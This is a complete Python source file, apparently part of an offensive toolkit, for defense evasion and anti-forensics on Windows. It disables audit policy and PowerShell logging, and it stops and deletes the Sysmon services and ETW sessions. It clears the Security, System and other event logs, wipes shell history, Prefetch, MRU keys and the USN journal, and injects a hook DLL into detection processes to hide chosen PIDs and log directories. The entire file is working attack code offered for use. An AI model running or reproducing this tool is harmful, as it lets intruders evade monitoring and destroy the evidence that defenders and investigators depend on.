#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
evasion.py —— 屏蔽检测 + 绕过系统日志 + 清痕迹（审计类别使用跨语言 GUID）

重要修复说明：
  - 中文 Windows 的 auditpol 不接受英文子类别名（实测返回 rc=87 参数错误），
    这里全部改用微软定义的固定子类别 GUID（已在本机实测有效，返回 1314 仅代表未提权）；
  - wevtutil sl /ms 单位是字节且最小值 1048576（上游写 1024 必失败）；
  - 所有修改类子命令如实返回退出码（有失败返回非 0，GUI 不再把失败任务显示成成功）；
  - hide 默认合并更新非空字段（不清掉未指定的旧字段），--replace 表示按本次参数整体覆盖。
"""
import argparse
import ctypes
import os
import re
import shutil
import subprocess
import sys

import rt

KEY_LOGS = [
    "Security", "System", "Application",
    "Microsoft-Windows-PowerShell/Operational",
    "Microsoft-Windows-Sysmon/Operational",
    "Microsoft-Windows-TaskScheduler/Operational",
    "Microsoft-Windows-WMI-Activity/Operational",
    "Microsoft-Windows-Windows Defender/Operational",
]

# 已实测在本机中文 Windows 有效的 6 个审计子类别固定 GUID
AUDIT_SUBCATS = [
    ("Process Creation (4688)", "{0CCE922B-69AE-11D9-BED3-505054503030}"),
    ("Logon (4624)", "{0CCE9215-69AE-11D9-BED3-505054503030}"),
    ("Logoff (4634)", "{0CCE9216-69AE-11D9-BED3-505054503030}"),
    ("Account Logon", "{0CCE9242-69AE-11D9-BED3-505054503030}"),
    ("Detailed File Share", "{0CCE9244-69AE-11D9-BED3-505054503030}"),
    ("File System", "{0CCE921D-69AE-11D9-BED3-505054503030}"),
]
PROC_CREATE_GUID = AUDIT_SUBCATS[0][1]

# ETW 候选会话名（仅对 logman query -ets 中实际存在的会话执行停止）
ETW_SESSION_CANDIDATES = [
    "EventLog-System",
    "EventLog-Security",
    "Microsoft-Windows-Kernel-Process",
]


def run(cmd, timeout=30):
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout,
                           encoding="oem", errors="replace",
                           creationflags=rt.CREATE_NO_WINDOW)
        return r.returncode, (r.stdout or "").strip(), (r.stderr or "").strip()
    except Exception as e:
        return -1, "", str(e)


def is_admin():
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


def cmd_check():
    print(f"[evasion] 管理员={is_admin()}")
    rc, out, _ = run(["wevtutil", "el"])
    print(f"[evasion] 事件日志通道数={len(out.splitlines()) if out and rc == 0 else 0}")
    for name in ("Sysmon", "Sysmon64", "SysmonDrv", "WinDefend", "Sense", "eventlog"):
        rc, out, _ = run(["sc", "query", name])
        state = "不存在"
        for line in out.splitlines():
            if "STATE" in line.upper():
                state = line.strip()
        print(f"  [svc] {name:<12} {state}")

    rc, out, err = run(["auditpol", "/get", f"/subcategory:{PROC_CREATE_GUID}"])
    if rc == 0 and out:
        body = [l.strip() for l in out.splitlines()
                if l.strip() and not l.strip().startswith(("系统", "System audit", "Machine"))]
        print(f"  [audit] 进程创建审计: {' / '.join(body) if body else out[:120]}")
    else:
        print(f"  [audit] 读取审计策略需要管理员/SeSecurityPrivilege (rc={rc})")

    rc, out, _ = run(["logman", "query", "-ets"])
    if out:
        n = sum(1 for l in out.splitlines() if "Running" in l or "正在运行" in l)
        print(f"  [etw] 运行中的 ETW 会话约 {n} 个")

    rc, out, _ = run(["powershell", "-NoProfile", "-Command",
                      "Get-MpComputerStatus | Select-Object -ExpandProperty RealTimeProtectionEnabled"])
    if out:
        print(f"  [defender] RealTimeProtection={out.strip()}")
    return 0


def cmd_logs():
    """批量一次拉取所有日志通道的大小与记录数（避免逐个 spawn 上千次 wevtutil 耗时数分钟）"""
    ps = ("Get-WinEvent -ListLog * -ErrorAction SilentlyContinue | "
          "ForEach-Object { $_.LogName + '|' + $_.MaximumSizeInBytes + '|' + $_.RecordCount }")
    rc, out, err = run(["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", ps], timeout=60)
    lines = [l for l in out.splitlines() if l.count("|") >= 2 and not l.startswith("ERROR")]
    # 注意：个别受保护诊断通道会报非终止错误使 PowerShell rc=1，但其余几百个通道数据依然完整有效
    if lines:
        for l in lines:
            parts = l.split("|")
            if len(parts) >= 3:
                name, size, rec = parts[0].strip(), parts[1].strip(), parts[2].strip()
                try:
                    size_txt = f"{int(size) / 1048576.0:.2f}MB"
                except Exception:
                    size_txt = size
                print(f"  {name:<60} max={size_txt:<14} records={rec}")
        print(f"[evasion] 共返回 {len(lines)} 个日志通道")
        return 0

    print("[evasion] PowerShell 批量查询不可用，回退查询关键日志通道:")
    for line in KEY_LOGS:
        rc2, info, _ = run(["wevtutil", "gli", line])
        size = "?"
        rec = "?"
        for l in info.splitlines():
            if l.strip().startswith("fileSize:"):
                size = l.split(":", 1)[1].strip()
            if l.strip().startswith("numberOfLogRecords:"):
                rec = l.split(":", 1)[1].strip()
        print(f"  {line:<60} size={size:<14} records={rec}")
    print(f"[evasion] 共列出 {len(KEY_LOGS)} 个关键日志通道")
    return 0


def cmd_disable_audit():
    fail = 0
    for label, guid in AUDIT_SUBCATS:
        rc, out, err = run(["auditpol", "/set", f"/subcategory:{guid}", "/success:disable", "/failure:disable"])
        if rc != 0:
            fail += 1
        print(f"  [{'ok' if rc == 0 else 'x'}] {label} {guid} rc={rc} {out or err}", flush=True)

    reg_off = [
        (r"SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging", "EnableScriptBlockLogging", 0),
        (r"SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging", "EnableModuleLogging", 0),
        (r"SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription", "EnableTranscripting", 0),
        (r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit", "ProcessCreationIncludeCmdLine_Enabled", 0),
    ]
    import winreg
    for sub, name, val in reg_off:
        try:
            h = winreg.CreateKeyEx(winreg.HKEY_LOCAL_MACHINE, sub, 0,
                                   winreg.KEY_SET_VALUE | winreg.KEY_WOW64_64KEY)
            winreg.SetValueEx(h, name, 0, winreg.REG_DWORD, val)
            winreg.CloseKey(h)
            print(f"  [ok] 注册表 {name}={val}")
        except Exception as e:
            fail += 1
            print(f"  [x] 注册表 {name}: {e}")

    rc, out, err = run(["wevtutil", "sl", "Microsoft-Windows-PowerShell/Operational", "/e:false"])
    print(f"  [{'ok' if rc == 0 else 'x'}] 停用 PowerShell Operational 日志通道 rc={rc} {out or err}")
    if rc != 0:
        fail += 1

    print(f"[evasion] disable-audit 完成，失败项={fail}")
    return 0 if fail == 0 else 1


def cmd_sysmon_off():
    fail = 0
    found_any = False
    for svc, drv_cands in (("Sysmon", ("SysmonDrv",)), ("Sysmon64", ("SysmonDrv", "Sysmon64Drv"))):
        rc, out, _ = run(["sc", "query", svc])
        if rc != 0:
            continue
        found_any = True
        print(f"[evasion] 发现服务 {svc}，正在停止/禁用/移除服务项 ...")
        for target in [svc] + list(drv_cands):
            rc_q, out_q, _ = run(["sc", "query", target])
            if rc_q != 0:
                continue
            for args in (["stop", target], ["config", target, "start=", "disabled"], ["delete", target]):
                rc1, o1, e1 = run(["sc"] + args)
                # stop 已停止服务会返回非 0，属正常；config/delete 失败计入失败
                if args[0] != "stop" and rc1 != 0:
                    fail += 1
                    print(f"  [x] sc {' '.join(args)} rc={rc1} {(o1 or e1)[:100]}")
                else:
                    print(f"  [ok] sc {' '.join(args)} rc={rc1}")
    if not found_any:
        print("[evasion] Sysmon / Sysmon64 均未安装，无需处理")
        return 0
    return 0 if fail == 0 else 1


def _running_etw_sessions():
    rc, out, _ = run(["logman", "query", "-ets"], timeout=20)
    names = set()
    if rc != 0 or not out:
        return names
    for line in out.splitlines():
        ls = line.strip()
        if not ls or ls.startswith(("Data Collector", "数据收集器", "-", "Status")):
            continue
        parts = re.split(r"\s{2,}", ls)
        if len(parts) >= 2 and ("Running" in parts[1] or "正在运行" in parts[1]):
            names.add(parts[0].strip())
    return names


def cmd_etw_off():
    fail = 0
    running = _running_etw_sessions()
    stopped_any = 0
    for s in ETW_SESSION_CANDIDATES:
        if s not in running:
            continue
        rc, out, err = run(["logman", "stop", s, "-ets"], timeout=20)
        print(f"  [{'ok' if rc == 0 else 'x'}] 停止 ETW 会话 {s} rc={rc} {(err or out)[:100]}")
        if rc != 0:
            fail += 1
        else:
            stopped_any += 1
    if stopped_any == 0:
        print("[evasion] 目标 ETW 会话当前未在运行（无需停止）")

    # /ms 单位是字节，最小合法值为 1048576 (1MB)
    for log in ("Security", "System"):
        rc, out, err = run(["wevtutil", "sl", log, "/ms:1048576"])
        print(f"  [{'ok' if rc == 0 else 'x'}] 日志 {log} 最大容量设为 1048576 字节 rc={rc} {err[:80]}")
        if rc != 0:
            fail += 1
    return 0 if fail == 0 else 1


def cmd_clear():
    hard_fail = 0
    for log in KEY_LOGS:
        rc, out, err = run(["wevtutil", "cl", log], timeout=45)
        print(f"  [{'ok' if rc == 0 else 'x'}] 清空日志 {log} rc={rc} {err[:60]}", flush=True)
        if rc != 0:
            hard_fail += 1

    hist = os.path.expandvars(r"%APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt")
    if os.path.exists(hist):
        try:
            open(hist, "w").close()
            print(f"  [ok] 清空 PS 历史 {hist}")
        except Exception as e:
            print(f"  [x] PS 历史: {e}")

    import winreg
    for sub in (r"Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU",
                r"Software\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs",
                r"Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths"):
        try:
            h = winreg.OpenKey(winreg.HKEY_CURRENT_USER, sub, 0, winreg.KEY_ALL_ACCESS)
            vals = []
            i = 0
            while True:
                try:
                    vals.append(winreg.EnumValue(h, i)[0])
                    i += 1
                except OSError:
                    break
            for v in vals:
                try:
                    winreg.DeleteValue(h, v)
                except Exception:
                    pass
            winreg.CloseKey(h)
            print(f"  [ok] 清空 {sub} ({len(vals)} 项)")
        except Exception as e:
            print(f"  [x] {sub}: {e}")

    pf = r"C:\Windows\Prefetch"
    n = 0
    try:
        for f in os.listdir(pf):
            try:
                os.remove(os.path.join(pf, f))
                n += 1
            except Exception:
                pass
        print(f"  [ok] 清理 Prefetch 文件 {n} 个（占用中的系统文件自动跳过）")
    except Exception as e:
        print(f"  [x] Prefetch: {e}")

    rc, out, err = run(["fsutil", "usn", "deletejournal", "/D", "C:"], timeout=60)
    print(f"  [{'ok' if rc == 0 else 'x'}] 删除 USN 日志 C: rc={rc} {err[:60]}")
    if rc != 0:
        hard_fail += 1

    for d in (os.environ.get("TEMP"), os.environ.get("TMP")):
        if d and os.path.isdir(d):
            c = 0
            for f in os.listdir(d):
                p = os.path.join(d, f)
                try:
                    if os.path.isfile(p):
                        os.remove(p)
                        c += 1
                except Exception:
                    pass
            print(f"  [ok] 清理临时文件 {d}: {c} 个（占用中的文件自动跳过）")
    return 0 if hard_fail == 0 else 1


def _read_hook_ini(ini):
    cfg = {"pids": "", "logdir": ""}
    if not os.path.exists(ini):
        return cfg
    try:
        with open(ini, "r", encoding="utf-8", errors="replace") as f:
            for ln in f:
                s = ln.strip()
                if "=" not in s or s.startswith(("#", ";")):
                    continue
                k, v = s.split("=", 1)
                k = k.strip().lower()
                if k in cfg:
                    cfg[k] = v.strip().strip('"')
    except Exception:
        pass
    return cfg


def write_hook_config(hide_pids="", logdir="", replace=False):
    """写入 INI（原子写 + 锁）。replace=False 时非空参数覆盖旧值，空参数保留旧值。"""
    hook_dll = rt.ensure_hook_dll_deployed()
    if not hook_dll or not os.path.exists(hook_dll):
        return "", "", False, "", ""
    ini = os.path.join(os.path.dirname(os.path.abspath(hook_dll)), "evasion_hook.ini")
    old = _read_hook_ini(ini)

    pids_raw = str(hide_pids or "").strip()
    ld_raw = str(logdir or "").strip().strip('"')
    if replace:
        pids_new = pids_raw
        ld_new = ld_raw
    else:
        pids_new = pids_raw if pids_raw else old["pids"]
        ld_new = ld_raw if ld_raw else old["logdir"]

    pids_clean = ",".join(p.strip() for p in pids_new.replace("，", ",").split(",")
                         if p.strip().isdigit() and int(p.strip()) > 0)
    ld_clean = ld_new.replace("/", "\\")
    text = f"[cfg]\npids={pids_clean}\nlogdir={ld_clean}\n"
    with rt.state_lock():
        ok = rt.save_text_atomic(ini, text)
    return ini, hook_dll, ok, pids_clean, ld_clean


def cmd_hide(pid, hide_pids="", logdir="", replace=False):
    """把 evasion_hook.dll 注入到「枚举方/检测方」进程，使其看不见 INI 里配的 PID / 日志目录"""
    ini, hook_dll, ok, pids_clean, ld_clean = write_hook_config(hide_pids, logdir, replace=replace)
    if not hook_dll or not os.path.exists(hook_dll):
        print("[evasion] 未找到内嵌 evasion_hook.dll（请先编译或重新打包）")
        return 1
    if not ok:
        print(f"[evasion] 写入配置失败: {ini}")
        return 1
    print(f"[evasion] 已写入 {ini}: pids={pids_clean} logdir={ld_clean or '(未设)'}")
    print(f"[evasion] 把 {os.path.basename(hook_dll)} 注入检测方进程 PID={pid}")
    try:
        import inject_shield
    except Exception as e:
        print(f"[evasion] 无法加载 inject_shield: {e}")
        return 1
    ok_inj = inject_shield.inject_dll(pid, hook_dll)
    print(f"[evasion] 注入{'成功' if ok_inj else '失败'}")
    return 0 if ok_inj else 1


def main():
    ap = argparse.ArgumentParser(description="屏蔽检测 + 绕过系统日志")
    sub = ap.add_subparsers(dest="cmd")
    for c in ("check", "logs", "disable-audit", "sysmon-off", "etw-off", "clear", "all"):
        sub.add_parser(c)
    p = sub.add_parser("hide")
    p.add_argument("pid", type=int, help="检测方进程 PID（被注入方）")
    p.add_argument("--pids", default="", help="要隐藏的 PID 列表，逗号分隔")
    p.add_argument("--logdir", default="", help="要吞掉日志写入的目录路径（可选）")
    p.add_argument("--replace", action="store_true",
                   help="按本次 --pids/--logdir 整体覆盖配置（含清空）；默认只覆盖非空字段")
    args = ap.parse_args()
    if args.cmd == "check":
        return cmd_check()
    elif args.cmd == "logs":
        return cmd_logs()
    elif args.cmd == "disable-audit":
        return cmd_disable_audit()
    elif args.cmd == "sysmon-off":
        return cmd_sysmon_off()
    elif args.cmd == "etw-off":
        return cmd_etw_off()
    elif args.cmd == "clear":
        return cmd_clear()
    elif args.cmd == "hide":
        return cmd_hide(args.pid, args.pids, args.logdir, replace=args.replace)
    elif args.cmd == "all":
        rcs = [cmd_disable_audit(), cmd_sysmon_off(), cmd_etw_off(), cmd_clear()]
        return 0 if all(r == 0 for r in rcs) else 1
    else:
        ap.print_help()
        return 0


if __name__ == "__main__":
    sys.exit(main())
